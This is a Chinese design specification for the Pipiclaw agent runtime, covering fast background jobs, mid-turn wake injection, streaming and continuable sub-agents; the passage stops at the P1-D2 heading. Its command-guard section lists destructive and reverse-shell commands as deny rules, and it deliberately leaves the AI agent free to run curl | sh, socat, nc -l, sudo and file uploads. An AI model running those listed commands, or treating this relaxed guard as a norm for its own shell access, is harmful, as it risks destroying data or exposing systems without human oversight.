# 080：Super Agent 反应式编排与异步推进（P0–P2）

| 字段 | 内容 |
| --- | --- |
| 状态 | 已实施（P0 + P1 + P2 全部落地） |
| 日期 | 2026-12-24 |
| 前置 | `src/jobs/`、`src/subagents/`、`src/runtime/durable-dispatch.ts`、[078 群聊延迟建卡与语义静默](../078-group-silent-and-deferred-card/design.md) |
| 范围 | 围绕“Super Agent 发起监控/工具/多子代理 → 毫秒级捕获结果 → 步间合流/空闲唤醒 → 流式可视化 → 中途纠偏/续聊/上下文 Fork”全链路，按 P0（后台作业与监控热路径）、P1（聊天步间唤醒注入 + 钉钉/Web API 流式唤醒）、P2（可对话与可 Fork 的活体子代理）三期系统升级；主力覆盖钉钉与 Web API，不涉及 TUI 专项改造 |

---

## 1. 背景与要解决的问题

Pipiclaw 的产品定位是长期运行的个人助手与 **Super Agent（总控编排者）**：它不仅亲自读写文件，更核心的是**组织外部工具、后台监控脚本与多个专业子代理协同干活，并在结果到达时迅速决策、纠偏、再派发，直至端到端闭环**。

在实际使用中（尤其配合本地部署的 `qwen4-35b-a3b` 这类 35B MoE 高速推理服务，以及高频的“盯同事回复 + 盯 PR/CI 状态 + 按条件自动跟进”工作流），对照 `deepseek-harness`（`dsh`）的丝滑体感，Pipiclaw 当前暴露出六个结构性卡点：

| # | 卡点 | 当前源码事实 | 对 Super Agent 体验的直接伤害 |
| --- | --- | --- | --- |
| **1** | **受限静态 Shell 文法掐死轮询/胶水脚本** | `src/security/shell-parse.ts` 默认拒绝 `while`/`until`/`if`/`case`/`{}`/`<<` heredoc/`$((...))`；`src/security/command-guard.ts` 拒绝非白名单命令中的 `$VAR`/`$(...)`、`bash script.sh` 以及 `python3 -c` 含 `subprocess` / `node -e` 含 `child_process` | 模型无法一句话拉起 `while + if + sleep` 后台监控脚本，连续撞 `RecoverableToolError`，被迫绕路或误用最小间隔 5 分钟且不传 stdout 的 `event_manage` |
| **2** | **后台作业把常态热路径做成了冷恢复路径，且存在 300s 强杀陷阱** | `src/jobs/launch.ts` 每次启动走 `setsid` + `ps` + `.ready` 50ms 轮询握手；`src/jobs/manager.ts` 完成依赖 `fs.watch` hint 再 fork shell 跑 `probeJobs`（漏事件等 10s sweep）；`bash(async:true)` 仍继承 300s 默认超时；前台超时直接 `SIGKILL`；`job op=poll` 写死 30s 阻塞且无增量游标 | 10–20 分钟的监控/构建只要模型忘传 `timeout` 就在第 5 分钟被强杀；退出到唤醒链路长、抖动大；无法非阻塞查看运行中增量日志，也无法在用户 steer 时中断等待 |
| **3** | **聊天侧缺少步间唤醒注入，与 `TaskLane` 割裂** | 聊天完成唤醒只能经 `DurableDispatch → ChannelQueue`（整轮串行，队列上限 5），只有独立会话的 `TaskLane` 通过 `runtime/task-input.ts` 做步间 `queueSteer` | 聊天正忙时到达的作业/子代理结果被迫憋到整轮结束再另开一轮发第二条消息；10–30 分钟的强交互盯梢处于“留在聊天缺编排、建 Task 太重丢语境”的断层 |
| **4** | **唤醒回合被强制静音，形成黑盒延迟感** | `src/runtime/turn-run.ts` 对所有唤醒传 `quiet: true`；`src/dingtalk/delivery.ts` 由此关闭单聊过程卡；`src/webapi/service.ts` 的 `SyntheticTurn` 吞掉全部 `tool.*`/`text.delta`/`reasoning.delta`/`commentary`，且 Web API 无会话级主动推送通道 | 唤醒回合若需多次工具调用（查消息→查 PR→发提醒→续监控），钉钉单聊几十秒无反馈；Web API 客户端只能等整轮跑完后靠轮询拉结果 |
| **5** | **内置子代理偏“一次性派单”，无续聊/Steer/Fork 且有 10s 卡顿** | `src/subagents/internal/` 使用纯内存 `Agent`，结算即销毁，不支持 `follow_up` 或运行中 steer；无父对话 `fork`（本地 Qwen4 每次都要重算长背景 prefill）；聊天内置委派默认同步卡住 `CHAT_SYNC_GRACE_MS = 10s` | 并行派发多个子代理时先白等 10 秒；发现方向微偏无法中途发一句话纠偏；无法复用父会话 KV Cache 前缀快速派生评审/续查子代理 |
| **6** | **唤醒上下文噪声高，对本地中小模型不够友好** | `src/jobs/completion.ts` 每次唤醒重复回显完整多行 `Command`；`src/agent/turn/turn-prompt.ts` 每轮无条件重复贴入未变化的 `<runtime_turn_context>` 并重扫 `tasks/` | 连续多轮监控唤醒时上下文迅速膨胀，浪费本地显存/带宽与云端输入 Token，也抬高了 35B MoE 模型的注意力分散风险 |

---

## 2. 设计原则、目标与非目标

### 核心原则

1. **热路径极速，冷路径兜底（双轨统一）**：99.9% 的常态运行发生在 daemon 存活期内——设计优先压榨热路径延迟（毫秒级启动、毫秒级退出感知、微秒级增量读、步间直接合流），同时保留 `setsid` + 落盘记录用于 daemon 崩溃/重启后的冷恢复接管，不牺牲 Pipiclaw 的长驻可靠性护城河。
2. **纯黑名单防灾难护栏（默认全部放行，效率与能力优先）**：Pipiclaw 是个人助手，默认安全逻辑彻底从“受限白名单”改为**“默认放行 + 极简高危黑名单（Default-Allow Blacklist）”**——删掉全部语法白名单、命令选项白名单、glob/变量白名单与 `unsupported-shell` 拒单；轻量词法切分仅用于避免引号/注释/heredoc 数据体里的普通文本误触发黑名单，**未命中黑名单即一律放行**。
3. **零配置膨胀与严格预算控制**：遵循 `AGENTS.md` 约束——不往 `config.jsonc` 增加数值调优开关；常驻 System Prompt 继续守住 `RUNTIME_PROSE_TARGET_UNITS ≤ 350`、`RUNTIME_PROMPT_TARGET_UNITS ≤ 700`；工具面优先在既有工具内统一演进（保持 `TOOL_SCHEMA_TARGET_UNITS = 3,000` 目标），降低本地模型选工具负担。
4. **严守分层 DAG 与 900 行单文件红线**：`src/jobs/manager.ts`（890 行）、`src/subagents/runs.ts`（893 行）、`src/runtime/bootstrap.ts`（894 行）、`src/webapi/service.ts`（737 行）均接近上限，新增职责一律拆入职责清晰的独立模块，确保 `npm run arch` 保持 `0/0/0` 基线。
5. **向后兼容协议与渐进交付**：按 **P0 → P1 → P2** 逐期合入；每期独立可测、独立见效，且不破坏既有钉钉普通会话与 OpenAI Responses 协议行为。

### 目标

- **P0（热路径打通）**：合法监控/轮询脚本一次过 `command-guard`；后台作业启动与退出感知降到毫秒级；`bash(async:true)` 消除 300s 陷阱，前台超时自动无损转后台；`job` 支持非阻塞增量读、可控短等待与 steer 中断；唤醒上下文显著瘦身。
- **P1（反应式循环与流式透出）**：聊天正忙时完成唤醒自动防抖合流并步间注入当前回合（保留 at-least-once 崩溃恢复）；修复 `turn_end` 与 steer/唤醒队列的答复截断竞态；钉钉单聊 `awaited` 唤醒支持延迟过程卡（`[SILENT]` 零卡片）；Web API 提供全量流式 `SyntheticTurn` + 会话级 SSE/WebSocket 实时推送。
- **P2（活体子代理协作）**：内置子代理持久化轻量会话并支持运行中 live steer 与结束后冷恢复 `follow_up`；支持 `fork: true` 继承父会话已完成前缀（含同模型 KV Cache 零失效快路径）；消除 10 秒并行派发卡顿；支持子代理中途主动向父代理汇报关键发现。

### 非目标

| 不做 | 理由 |
| --- | --- |
| **TUI（`src/tui/`）专项改造** | 已明确主力渠道为钉钉与 Web API；TUI 维持小而精伴侣客户端定位，仅自然保持对 Web API 的兼容 |
| **引入 OS 级容器/沙箱（`bwrap`/Landlock）作为普通 `bash` 默认前置** | 按决策 1A 本次聚焦精准放宽 `command-guard`；OS 沙箱可留作后续独立安全增强议题 |
| **重做或替换 `TaskLane`** | `TaskLane` 专注小时~天级离线项目、预算治理与 `optimize`/`compete`/`evolve`；本 Spec 补强的是聊天内秒~30 分钟的高交互反应式编排，与 `TaskLane` 互补 |
| **让子代理支持无限递归嵌套** | 维持单层委派边界（子代理不暴露 `subagent*`/`task_*`），保持可预测性与成本可控 |
| **新增用户侧新配置项或兼容旧数据迁移脚本** | 遵循 `AGENTS.md` 工程规则：不增加微调参数，不做历史迁移器 |

---

## 3. 总体架构与端到端反应式时序

```mermaid
flowchart TB
    subgraph channels [主力渠道（P1）]
        DT["钉钉 Transport<br/>单聊 awaited 延迟过程卡<br/>[SILENT] 零卡片"]
        API["Web API Transport<br/>GET /v1/conversations/:id/events (SSE)<br/>WS conversation.subscribe<br/>全量流式 SyntheticTurn"]
    end

    subgraph runtime [运行时编排（P1）]
        ING["Ingress + ChannelQueue"]
        DD["DurableDispatchService<br/>磁盘外发箱 + 竞态立即重排"]
        WI["WakeInjector<br/>80ms 合流 + 忙时步间注入 / 闲时开新轮"]
    end

    subgraph agent [聊天会话与 AgentLoop（P0 + P1）]
        RUN["ChannelRunner + SessionHost<br/>变更追踪 <runtime_turn_context><br/>turn_end 队列感知防截断"]
        SDK["pi AgentSession<br/>agent.steer() 步间注入"]
    end

    subgraph exec [热路径执行层（P0 + P2）]
        GUARD["command-guard（P0-D1）<br/>完整控制流解析 + 精准高危黑名单"]
        JOBS["DeskJobManager 双轨引擎（P0-D2/D3）<br/>热：HostExecutor.spawnManaged + exit 事件 + modelCursor<br/>冷：detached file fd + setsid 跨重启接管"]
        SUB["SubAgentRunManager（P2）<br/>内置 continuable session + live steer<br/>fork 父前缀（KV Cache 快路径）+ report_parent"]
    end

    DT <--> ING
    API <--> ING
    ING <--> RUN
    RUN <--> SDK
    SDK --> GUARD --> JOBS
    SDK --> SUB
    JOBS -->|"毫秒级结算"| DD
    SUB -->|"完成 / 主动进展"| DD
    DD --> WI
    WI -->|"忙时：步间注入 + 消费确认"| RUN
    WI -->|"闲时：立即唤醒新轮"| ING
    RUN -->|"结构化 TurnEvent 流"| DT
    RUN -->|"全量流式 LiveResponse"| API
```

### 典型 Super Agent 多轮监控与子代理协同闭环时序

```mermaid
sequenceDiagram
    participant U as 用户(钉钉/Web API)
    participant R as ChannelRunner (主会话)
    participant J as DeskJobManager (热路径)
    participant S as 内置 SubAgent (fork/continuable)
    participant WI as DurableDispatch + WakeInjector

    U->>R: "帮我盯着同事回复和 PR 状态，同时派个代理审查风险"
    R->>J: bash(async:true, "while ... sleep 30; done")
    Note over J: command-guard 放行控制流<br/>spawnManaged(<5ms) detached + spillFile fd
    J-->>R: jobId (默认 1h 上限，无 300s 强杀)
    R->>S: subagent(fork:true, role:"reviewer", ...)
    Note over S: 同模型 KV Cache 快路径(<1s Prefill)<br/>并向父会话秒级返回 runId
    S-->>R: [Dispatched] runId
    R-->>U: "已启动后台监控与审查代理，有动静立刻跟进。"

    Note over R: 频道空闲；主会话零占用

    S->>WI: 审查完成 (settle)
    WI->>R: 空闲 → 立即开新轮 (awaited 流式可见)
    Note over R,U: 钉钉单聊 1.2s 按需过程卡 / Web API SSE 实时推流

    J->>WI: 监控脚本命中新回复，进程 exit 0 (<5ms)
    Note over WI: 检测到 R 正忙(streaming) → 80ms 合流步间注入 agent.steer()
    WI->>R: 注入 JOB 完成(≤2KB 增量直接内联，无冗长 Command)
    R->>R: 下一步同时看到审查结论 + 同事最新回复
    R->>J: 续启下一轮监控 job2
    R-->>U: 一次性给出综合判断、推进动作与新监控状态
```

---

## 4. P0 详细设计：后台作业与条件监控高速热路径

### P0-D1：`command-guard` 彻底改为“默认放行 + 极简高危黑名单”（决策 1A）

**问题根源**：当前 `src/security/shell-parse.ts` 与 `src/security/command-guard.ts` 本质上是一套**默认拒绝的白名单机制**——内置了 `WRAPPER_OPTIONS` 选项白名单、`FIND_OPERANDS` 参数白名单、允许 glob 的命令白名单、允许 `$VAR` 的命令白名单（仅 `echo`/`printf`）、以及只允许 `for` 的控制流语法白名单；凡是不在白名单里的合法 Bash 写法一律抛 `ShellSyntaxError`（`unsupported-shell`）拒跑。这套实现超过 800 行，维护重、误杀极高，严重拖累个人 Super Agent 的效率与能力。

#### 1. 架构切换：从“白名单拒单”→“纯黑名单（Default-Allow）”

核心原则只有一句话：**一切命令默认放行，仅当显式命中灾难黑名单（或用户自定义的 `additionalDenyPatterns`）时才拦截。**

1. **删除全部白名单拦截逻辑**：
   - 删除 `unsupported-shell` 拒单类别、`ShellSyntaxError`、`SHELL_DYNAMIC`、`WRAPPER_OPTIONS` 严格参数白名单、`FIND_OPERANDS` 严格选项白名单，以及 `src/tools/bash.ts` 中的 `unsupported-shell` 分支；
   - 不再对任何 Shell 控制流、变量展开、命令替换、通配符、heredoc、脚本文件或内联解释器（`python3 -c`、`node -e` 等）做准入限制。
2. **极简容错词法切分（`src/security/shell-parse.ts`，~100 行，永不因语法拒单）**：
   - 保留词法切分的**唯一目的**是消除“纯字符串正则黑名单”的误杀（例如 `echo "rm -rf /"`、`git commit -m "fix shutdown bug"`、`cat <<EOF\nsudo ...\nEOF` 里只是普通文本，不应触发黑名单）；
   - 切分器只做三件轻量的事：
     1. 尊重单/双引号、反斜杠转义、行尾 `#` 注释与 heredoc 数据体（仅当命令本身是 `bash`/`sh` 等 Shell 解释器消费 heredoc 时才继续扫描正文）；
     2. 按命令分隔符（`;`、`|`、`&&`、`||`、`&`、换行、`(...)`、`$(...)`、`` `...` ``）及控制流引导词（`if`/`then`/`elif`/`else`/`fi`/`while`/`until`/`for`/`do`/`done`/`case`/`esac`/`{`/`}`/`!`）切出候选命令原子 `words[]`；
     3. 跳过开头的环境变量赋值（`FOO=1`）及常见透明包装前缀（`env`/`timeout`/`nohup`/`setsid`/`time`/`nice`/`xargs`，**不校验选项合法性，遇到不认识的 `-xxx` 直接跳过找下一个词**），以及 `bash -c '<字面量>'` 的字面脚本文本做浅层递归（最大深度 6）；
   - **任何未识别语法都平滑跳过并放行**，仅拒绝含 NUL（`\0`）字节的非法输入（Node `spawn` 本身亦不接受）。

#### 2. 极简灾难黑名单（`src/security/command-guard.ts`）

未命中以下 4 组黑名单（及用户 `additionalDenyPatterns`）的命令**一律放行**：

| 类别 | 黑名单规则（精准命中才拦截） | 说明 |
| --- | --- | --- |
| **1. 毁灭性磁盘/目录擦除** (`destructive-file-op`) | ① `rm` 同时带递归标志（`-r`/`-R`/`--recursive`）且参数直接命中 `/`、`/*`、`~`、`~/`、`$HOME`、`$HOME/`、`${HOME}`、`.`、`./*`、`..`、`../`、`*`<br>② `find` 根目录为 `/`、`/*`、`~`、`$HOME` 且带 `-delete` 或 `-exec rm`<br>③ `mkfs*`、`wipefs`、`shred`<br>④ `dd` 目标 `of=/dev/(sd\|nvme\|hd\|vd\|disk)*` | 常规清理如 `rm -rf ./dist`、`rm -rf "$tmpdir"`、`find . -name '*.pyc' -delete` 全部自然放行 |
| **2. 整机关机与杀 1 号进程** (`system-manipulation` / `process-manipulation`) | ① `shutdown`、`reboot`、`halt`、`poweroff`、`init 0` / `init 6`<br>② `kill` 带 `-9`/`-KILL` 且目标为 `1` 或 `-1` | 日常进程管理如 `pkill`、`killall`、`systemctl --user`、`launchctl` 全部自然放行 |
| **3. 改系统账户/特权位** (`privilege-escalation`) | `su root`、`passwd`、`visudo`、`setcap`、`chmod +s`、`chown root` | `sudo` 及普通用户态一切命令均自然放行 |
| **4. 明确反弹 Shell / 混淆管道 / 容器特权逃逸** (`network-abuse` / `obfuscation` / `container-escape`) | ① `base64 -d \| sh/bash`<br>② `bash -i` 重定向或 `/dev/tcp/`、`/dev/udp/` 网络重定向<br>③ `nsenter`、`docker run/exec --privileged` | `curl \| sh`、`wget`、`nc -l`、`socat`、`curl --upload-file`、`python3 -c subprocess`、`node -e child_process`、`eval "$(fnm env)"`、`source .venv/bin/activate`、`bash ./poll.sh` 全部自然放行 |
| **5. 用户自定义** | `security.commandGuard.additionalDenyPatterns`（黑名单追加）与逐原子锚定的 `allowPatterns`（黑名单豁免）；另支持 `security.commandGuard.enabled: false` 一键全关 | 个人可自由按需加减规则 |

3. **复用同步覆盖 `events` 的 `preAction`**：`events` 共用 `guardCommand`，同步切换为纯黑名单默认放行。

---

### P0-D2：双轨制后台作业引擎（热路径直持句柄 + 冷路径跨重启接管）

#### 关键工程难题：如何在 POSIX 上同时做到“热路径零延迟”与“Daemon 崩溃/重启后子进程存活无 SIGPIPE”？

如果父进程通过 `stdio: ["ignore", "pipe", "pipe"]` 启动后台子进程，一旦 daemon 崩溃或重启，pipe 读端关闭会导致 detached 子进程下次写 stdout 时收到 **`SIGPIPE` 意外死亡**，破坏重启接管承诺。

**解法（文件 fd 直写 + 原生 `ChildProcess` 句柄 + 偏移游标）**：

```mermaid
flowchart LR
    subgraph hot ["热路径：Daemon 存活（99.9% 常态）"]
        SP["HostExecutor.spawnManaged()<br/>openSync(spillFile, 'a', 0o600)<br/>spawn(bash, ['-c', inner], { detached: true, stdio: ['ignore', fd, fd] })"]
        EXIT["child.once('exit', code, signal)<br/>毫秒级结算 (<5ms)"]
        READ["modelCursor 偏移增量读<br/>fileStore.readBytes(spillFile, { start: modelCursor })"]
        KILL["直接 process.kill(-pid, SIGTERM→SIGKILL)<br/>timer 精确超时控制"]
    end

    subgraph cold ["冷路径：Daemon 重启 / Mock Executor 回落"]
        RES["restore() 读取 state/jobs/<desk>/*.json"]
        OBS["JobCompletionObserver + probeJobs + 10s sweeper"]
        K2["killJob() (校验 lstart / pgid)"]
    end

    SP -->|"同一子进程：detached + 写 spillFile + 退出原子写 .exit"| EXIT
    SP -->|"异步非阻塞补采 lstart 落盘"| RES
    SP -.->|"若 daemon 退出，fd 仍指向文件，无 SIGPIPE"| RES
```

1. **扩展 `src/executor.ts`（Layer 1）**：
   - 在 `Executor` 接口新增**可选方法** `spawnManaged?(command: string, options: ManagedSpawnOptions): Promise<ManagedProcess>`（保持既有测试 fake `Executor` 100% 兼容）：
     ```ts
     export interface ManagedSpawnOptions {
       cwd?: string;
       env?: Record<string, string>;
       /** Absolute path where stdout & stderr are appended directly (mode 0600, SIGPIPE-safe across daemon restarts). */
       spillFile: string;
       /** Atomic exit-code file written by the wrapper shell on natural exit (for cold restart adoption). */
       exitFile: string;
     }

     export interface ManagedProcess {
       readonly pid: number;
       /** Equal to `pid` on POSIX when `detached: true` created a new session/process group. */
       readonly pgid: number;
       /** Resolves immediately (<5ms) when the child exits in this process lifetime. */
       readonly exited: Promise<{ code: number | null; signal: NodeJS.Signals | null }>;
       /** Terminate the process group (SIGTERM -> graceMs -> SIGKILL). Idempotent. */
       terminate(graceMs?: number): Promise<"terminated" | "already-gone">;
       /** Detach the handle from the Node event loop (`child.unref()`). */
       unref(): void;
     }
     ```
   - `HostExecutor.spawnManaged` 实现要点：
     - 父进程同步以 `O_WRONLY | O_CREAT | O_APPEND`（`0o600`）打开 `spillFile` 获得 `fd`；
     - 用极薄内层命令包装用户命令，仅负责退出时原子写 `exitFile` 并透传退出码：
       `(\n${command}\n)\n__pc_rc=$?; printf '%s\n' "$__pc_rc" > ${exitTmp} && mv -f ${exitTmp} ${exitFile}; exit "$__pc_rc"`
     - `spawn(RESOLVED_SHELL.path, ["-c", wrapped], { detached: true, stdio: ["ignore", fd, fd], cwd, env })`，spawn 后立刻 `closeSync(fd)`（子进程独立持有文件描述表项，daemon 重启无 `SIGPIPE`）并调用 `child.unref()`；
     - 异步后台 best-effort 采样 `lstart`（Linux 下还可记录 `/proc/<pid>/stat` start ticks）写入持久化记录，**不阻塞 `start()` 返回**。
2. **拆分独立模块 `src/jobs/live-process.ts`（Layer 7）**：
   - 管理所有本进程直持的 `ManagedProcess` 句柄、热路径精确超时 `setTimeout`（unref）、以及基于 `modelCursor` 的增量读取方法：
     - `readDelta(record, fileStore, maxBytes)`: 从 `record.modelCursor` 读到当前文件尾，推进 `record.modelCursor`（记录在内存 + 终态持久化，避免大文件重复读和重复喂给模型）；
     - 进程退出时由 `child.once("exit")` 直接进入 `reconcileQueue.run(id, ...)` 完成终态结算（**不再经过 `fs.watch`、不再 fork `probeJobs`、不需要为热路径作业启动 10 秒 `sweepTimer`**！）；
     - 只有存在冷路径接管作业（`restore()` 恢复的无句柄作业，或不支持 `spawnManaged` 的测试 Executor）时才按需启用 `JobCompletionObserver` + `sweepTimer`。
   - **收益**：启动延迟从 `60–200ms+` 降至 `< 5ms`；退出到唤醒派发从 `100ms–10,000ms` 降至 `< 10ms`；彻底消除 `src/jobs/manager.ts` 逼近 900 行的问题（拆出后降至 ~700 行）。

---

### P0-D3：`bash` 超时重构、`promoteOnTimeout` 与 `job` 工具升级

#### 1. `bash` 工具（`src/tools/bash.ts`）

| 场景 | 当前默认 | P0 升级后 |
| --- | --- | --- |
| **前台默认超时** | 300s 后 `SIGKILL` | **`DEFAULT_BASH_TIMEOUT_SECONDS = 120`**（2 分钟）；在具备 `jobManager` 的持久聊天/任务会话中，**超时自动晋升后台（`promoteOnTimeout`）**而非杀进程 |
| **`async: true` 默认超时** | 仍继承 300s 强杀（隐蔽大坑） | **`DEFAULT_ASYNC_JOB_TIMEOUT_SECONDS = 3600`**（1 小时，与外部子代理对齐）；模型可按需传更短（如 1200s）或更长显式 `timeout`（上限 `86400`s） |
| **每工位并发上限** | `MAX_RUNNING_JOBS = 5` | **`MAX_RUNNING_JOBS = 10`**（与 `dsh` 对齐） |

**`promoteOnTimeout` 精确语义**：
1. 当 `jobManager` 存在、`!runAsync`、且当前运行数 `< MAX_RUNNING_JOBS` 时，前台 `bash` 调用 `jobManager.startAttached(...)` 启动附着态作业（`attached: true`：暂不落盘进持久化目录、不在 `job op=list` 暴露、不触发完成唤醒）：
   - **在 `timeout` 内结束**：直接读取完整输出，调用 `jobManager.discardAttached(id)` 清理临时状态与（未截断时的）spill 文件，返回与原前台 `bash` 完全一致的文本与 `details`（含 `exitCode`、`producedOutput`）；
   - **超过 `timeout` 仍运行**：调用 `jobManager.detach(id)` 晋升为正式后台作业（落盘 `state/jobs/<desk>/<id>.json`、`notify: true`、`timeoutSeconds = DEFAULT_ASYNC_JOB_TIMEOUT_SECONDS`、任务步骤自动绑定 `taskId`），消费读取截至当前的全部输出（推进 `modelCursor`），返回：
     ```text
     <截至当前的输出尾部>

     [Still running after 120s; promoted to background job <id>. Finish independent work and end the turn — completion will wake this session with new output. Use job op=cancel if no longer needed.]
     ```
   - **在晋升前被 `/stop` 中断（`signal.aborted`）**：立刻 `terminate()` 该附着态进程，读取已有部分输出，清理附着态记录，返回中断结果（保持前台 `/stop` 原语义）；
   - **若后台并发已满**：自动退回原有 `executor.exec()` 前台路径（超时终止并提示），不拒绝前台短命令。

#### 2. `job` 工具升级（`src/tools/job.ts`）

保持**单一 `job` 工具**（不新增工具数量，Schema 单位增量 < 60u），将 `op` 升级为更清晰的三动词，并赋予消费游标与 Steer 可中断能力：

```ts
const jobSchema = Type.Object({
	op: Type.Union([Type.Literal("list"), Type.Literal("output"), Type.Literal("cancel")], {
		description:
			'"list" background jobs, "output" to read incremental output since last read (optionally wait), or "cancel" running jobs.',
	}),
	ids: Type.Optional(Type.Array(Type.String(), { description: "Target job ids. Required for cancel; optional for output (omit to inspect all running/recent jobs)." })),
	wait: Type.Optional(Type.Boolean({ description: "For op=output: wait until a target job finishes or timeout expires (default false: non-blocking instant read)." })),
	timeout: Type.Optional(Type.Integer({ minimum: 1, maximum: 300, description: "Max wait seconds when wait=true (default 30, max 300)." })),
});
```

关键语义契约：
1. **默认非阻塞增量读（`op="output", wait=false`）**：直接返回 `ids` 自上次读取以来的新增输出（推进 `modelCursor`）与实时状态（`running` / `completed` / `failed` / `cancelled` / `lost`、耗时、退出码、完整日志路径）；无新输出返回 `(no new output)`，**微秒级返回不阻塞**。
2. **可控短等待 + Steer 提前释放（`op="output", wait=true`）**：
   - 使用热路径 `CompletionSignal`（由 `child.once("exit")` 立即 publish，不再每 3s 轮询 `probeJobs`！）；
   - 新增会话级 **steer 中断信号（`onUserSteer` / `steerSignal`）** 传入 `createJobTool`：若等待期间收到用户发来的新 steer 消息，**立即结束 `wait` 并返回作业当前增量输出与状态（标注 `interrupted by user steer; job still running`），绝不取消作业本身**！
3. **消费撤回防重**：
   - 若 `op="output"` 读走了一个已结算作业的终态输出，通知运行时撤回该作业尚未消费的完成唤醒（`durableDispatch.cancelIfPending(jobWakeDispatchId(desk, id))`），避免下一轮再重复唤醒模型处理同一结果！

---

### P0-D4：唤醒降噪、`<runtime_turn_context>` 变更追踪与指引精修

1. **精简作业完成唤醒（`src/jobs/completion.ts`）**：
   - **移除 `Command: ${record.command}`** 完整多行脚本回显（只保留单行 `label`，首行截断至 120 字符）；
   - **基于 `modelCursor` 按预算内联未读增量**（`WAKE_INLINE_BYTES = 2048`）：
     - 若未读字节 ≤ `2048`：直接在唤醒时消费游标并内联完整未读输出（`Output:\n<delta>`，空则 `No new output.`），模型无需多花一轮调 `job op=output`；
     - 若未读字节 > `2048`：不移动游标或只给末尾预览（≤ 2000B）+ `Full output: <spillFile>`，模型按需 `read`/`grep` 或 `job op=output`。
   - 唤醒文案瘦身为高信噪比格式：
     ```text
     [JOB:<id>] "<label>" finished: <status> (<exit>, <duration>).
     Output:
     <delta or tail>
     Full output: <spillFile>
     Continue what was waiting on this job. If nothing needs a reply or follow-up, respond with exactly [SILENT].
     ```
2. **`<runtime_turn_context>` 变更追踪（`src/agent/turn/turn-context.ts` + `turn-pipeline.ts`）**：
   - 在 `SessionHost` 记录最近一次已成功提交给模型的 `lastCommittedTurnContextFingerprint`（覆盖 `workspaceDir`、`desk`、`deskDir`、`cwd`、`channelId`、`channelLabel`）；压缩（`onAdopt`）或会话重建时清空该指纹；
   - 当本轮无 `groupContext` 且指纹与上次完全一致时，**不再重复注入 `<runtime_turn_context>`**！仅在首轮、压缩后首轮、环境变化（如 `/desk cwd` 切换）、或含 `groupContext` 的群聊回合才注入；
   - **任务摘要快速短路**：若本工位 `tasks/` 目录 `mtime` 未变且上次扫描结果为空，免去每次唤醒重复 `readdir` + 解析任务文件，显著降低唤醒前准备耗时。
3. **常驻指引与 Playbook 同步**：
   - 在 `src/tools/bash.ts` 的 `async` 参数描述中直接写清默认 1 小时上限与监控用法（模型无需先读 playbook 即可一次写对）；
   - 更新 `src/playbooks/background-jobs.md` 与 `src/playbooks/event-scheduling.md`（同步 `op=output`、`promoteOnTimeout`、3600s 异步默认上限，以及“短中程监控用 `bash async:true`，长周期定时巡检用 `event_manage`”的分界）；
   - 执行 `npm run playbooks:measure` 确认所有 prompt 预算不超标。

---

## 5. P1 详细设计：聊天步间唤醒注入与主力渠道流式可视化

### P1-D1：聊天侧步间唤醒注入（`src/runtime/wake-injection.ts`）

#### 设计目标
当频道**正在执行聊天回合**时，到达的后台完成唤醒（`JOB`、`SUBAGENT`，以及 P2 的 `SUBAGENT_UPDATE`）不再在 `ChannelQueue` 外干等整轮结束再另开一轮，而是**直接合并注入当前回合的下一步**，让模型在同一次思考与交付中自然消化全部最新进展；当频道**空闲**时，立即开启新回合。

#### 核心状态机与防丢事务不变量

```mermaid
sequenceDiagram
    participant DD as DurableDispatchService
    participant WI as WakeInjector (src/runtime/wake-injection.ts)
    participant CR as ChannelRunner
    participant SDK as pi AgentSession (agent.steer)

    DD->>WI: tryInjectOrEnqueue(wakeEvent)
    alt 频道空闲 / 不可注入（compacting、stopping、非 coalescable EVENT）
        WI-->>DD: fallback → ingress.enqueueEvent(wakeEvent)（原有空闲/排队路径）
    else 频道正忙(streaming) 且 isCoalescableWake(event) 且绑定一致
        WI->>WI: 进入该频道 80ms 防抖批缓冲（合并并发到达的多个完成唤醒）
        WI->>DD: claimForInjection(ids) → 标记 running + lease
        WI->>CR: runner.injectWake(mergedText, dispatchIds)
        CR->>SDK: session.agent.steer(userMessageWithHiddenTag)
        Note over SDK: 在当前工具批次完成后、下一次 LLM 请求前领取
        SDK-->>CR: message_start(user) → 命中 wakeTag，登记 consumedWakeDispatchIds
        Note over CR: 回合自然结束进入 finishTurn()
        alt 已被消费 且 stopReason 非 error/aborted
            CR->>DD: markCompleted(consumedIds)
        else 未被消费（回合抢先退出）或回合中断/失败
            CR->>SDK: clearSteeringQueue() 防残留污染下轮
            CR->>DD: requeueImmediate(unconsumedIds)（零退避立刻作为空闲新轮执行）
        end
    end
```

#### 关键细节与边界保护
1. **规避 `pi-agent-core` 默认 `steeringMode: "one-at-a-time"` 陷阱**：
   - `pi-agent-core` 默认每次步间只从 `steeringQueue` 取 1 条消息。`WakeInjector` 通过 **80ms 频道级防抖窗口**把同一瞬间结算的多个作业/子代理结果（复用 `mergeCompletionWakes`，上限 `MAX_COALESCED_WAKES = 6`）拼成**一条聚合用户消息**再调用 `session.agent.steer(...)`，确保一次 LLM 请求消化全部并行结果。
2. **严格消费确认（绝不丢唤醒，也不重复唤醒）**：
   - `ChannelRunner.injectWake(text, dispatchIds)` 在 `SessionHost.runPrompt` 资源门控内同步校验 `!retired && phase === "streaming" && !stopRequested && !isCompacting()`；
   - 用 WeakMap（或隐藏元数据对象挂载在传入 `agent.steer(msg)` 的 `AgentMessage` 实例引用上，**不向模型正文泄露任何内部 ID 标记**！）把 `dispatchIds` 绑定到该条消息对象；
   - `session-events.ts` 在 `isMessageStartEvent` 观察到该 `event.message` 对象引用真正进入 SDK 循环时，把其绑定的 `dispatchIds` 记入 `runState.consumedWakeDispatchIds`；
   - `turn-run.ts` 的 `finishTurn` 统一结算：
     - 已消费且本轮非 `aborted`/`error` → `durableDispatch.markCompleted(id)`；
     - 未消费（典型竞态：注入时循环刚好走到 `agent_end` 前一微秒）→ 清理队列残留并调用新增的 `durableDispatch.requeueImmediate(id)`（立刻置 `pending`、`nextAttemptAt = undefined`、不递增失败退避、同 tick `drainRecord` 入队开启空闲新轮！）；
     - 已消费但本轮被 `/stop` 中断或异常报错 → `markRetryable(id)`（保留原有重试与 `[REDELIVERY:N]` 幂等提示）。
3. **定时周期巡检（`EVENT`）不插队**：
   - 只有 `isCoalescableWake(event)`（`JOB` / `SUBAGENT` 完成唤醒）与 P2 的 `SUBAGENT_UPDATE` 走步间注入；普通定时 `EVENT` 继续走 `ChannelQueue`，避免定时提醒打断用户正在进行的复杂交互回合。

---

### P1-D2：修复 `turn_end(toolResults=[])` 与步间队列的答复锁死竞态

